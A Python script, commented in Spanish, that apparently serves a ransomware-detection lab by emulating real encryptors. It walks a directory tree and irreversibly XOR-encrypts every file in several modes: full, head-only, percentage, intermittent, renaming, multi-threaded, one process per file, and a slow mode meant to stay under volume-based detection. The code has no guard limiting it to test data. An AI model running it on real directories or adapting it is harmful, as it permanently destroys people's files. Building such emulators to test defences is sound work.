#!/usr/bin/env python3
"""Emulador de cifradores para el lab de ransomware de Arx (rc8). Reproduce lo que hacen los de verdad (documentado por
SentinelOne, Rapid7, Splunk, Cybereason, Check Point), sin red y sin nada que no sea cifrar los ficheros de prueba:

  full      cada fichero entero, en su sitio (O_RDWR)                          el clásico
  head      solo los primeros 4 KB, en su sitio                                BlackCat «head only», Kyber > 1 MB
  percent   el primer 10 %, en su sitio                                        Orova, Qilin «percent»
  dot       16 bytes sí, 16 no, en su sitio                                    LockFile, BlackCat «dot pattern»
  newfile   lee, escribe <nombre>.lockd cifrado y borra el original            la mayoría de familias en Linux
  rename    en su sitio y renombra a <nombre>.lockd                            LockBit, BlackMatter
  threads   «full» con 4 hilos sobre la cola de ficheros                       LockBit, ESXi
  perfile   un proceso por fichero                                             evitar el seguimiento por proceso
  sorted    «full», recorriendo por orden alfabético
  slow      «full», un fichero cada 2 s                                        bajo el radar del volumen

Recorre como el ransomware: os.listdir (el orden del núcleo), directorio a directorio. La clave es aleatoria y se
tira: los ficheros de prueba no se recuperan (no hace falta: los crea el lab).
"""
import os
import sys
import threading
import time

EXT = ".lockd"


def keystream(n: int) -> bytes:
    return os.urandom(n)


def xor(data: bytes) -> bytes:
    k = keystream(len(data))
    return bytes(a ^ b for a, b in zip(data, k))


def in_place(path: str, start: int, length: int | None, stride: int | None = None) -> None:
    fd = os.open(path, os.O_RDWR)
    try:
        size = os.fstat(fd).st_size
        n = size - start if length is None else min(length, size - start)
        data = os.pread(fd, n, start)
        if stride:
            out = bytearray(data)
            for i in range(0, len(out), stride * 2):
                chunk = bytes(out[i:i + stride])
                out[i:i + stride] = xor(chunk)
            data = bytes(out)
        else:
            data = xor(data)
        os.pwrite(fd, data, start)
    finally:
        os.close(fd)


def encrypt(path: str, mode: str) -> None:
    if mode in ("full", "threads", "sorted", "slow", "perfile"):
        in_place(path, 0, None)
    elif mode == "head":
        in_place(path, 0, 4096)
    elif mode == "percent":
        in_place(path, 0, max(16, os.path.getsize(path) // 10))
    elif mode == "dot":
        in_place(path, 0, None, stride=16)
    elif mode == "rename":
        in_place(path, 0, None)
        os.rename(path, path + EXT)
    elif mode == "newfile":
        with open(path, "rb") as f:
            data = f.read()
        with open(path + EXT, "wb") as f:
            f.write(xor(data))
        os.unlink(path)


def files_of(top: str, sort: bool) -> list[str]:
    out = []
    stack = [top]
    while stack:
        d = stack.pop(0)
        names = os.listdir(d)
        if sort:
            names = sorted(names)
        for n in names:
            p = os.path.join(d, n)
            if os.path.isdir(p) and not os.path.islink(p):
                stack.append(p)
            elif os.path.isfile(p) and not n.endswith(EXT):
                out.append(p)
    return out


def main() -> int:
    mode, top = sys.argv[1], sys.argv[2]
    if mode == "perfile" and len(sys.argv) > 3:
        encrypt(sys.argv[3], "full")
        return 0
    paths = files_of(top, sort=mode == "sorted")
    if mode == "threads":
        lock = threading.Lock()

        def work():
            while True:
                with lock:
                    if not paths:
                        return
                    p = paths.pop(0)
                try:
                    encrypt(p, mode)
                except OSError:
                    pass
        ts = [threading.Thread(target=work) for _ in range(4)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        return 0
    for p in paths:
        try:
            if mode == "perfile":
                os.spawnv(os.P_WAIT, sys.executable, [sys.executable, __file__, "perfile", top, p])
            else:
                encrypt(p, mode)
        except OSError:
            pass
        if mode == "slow":
            time.sleep(2)
    return 0


if __name__ == "__main__":
    sys.exit(main())
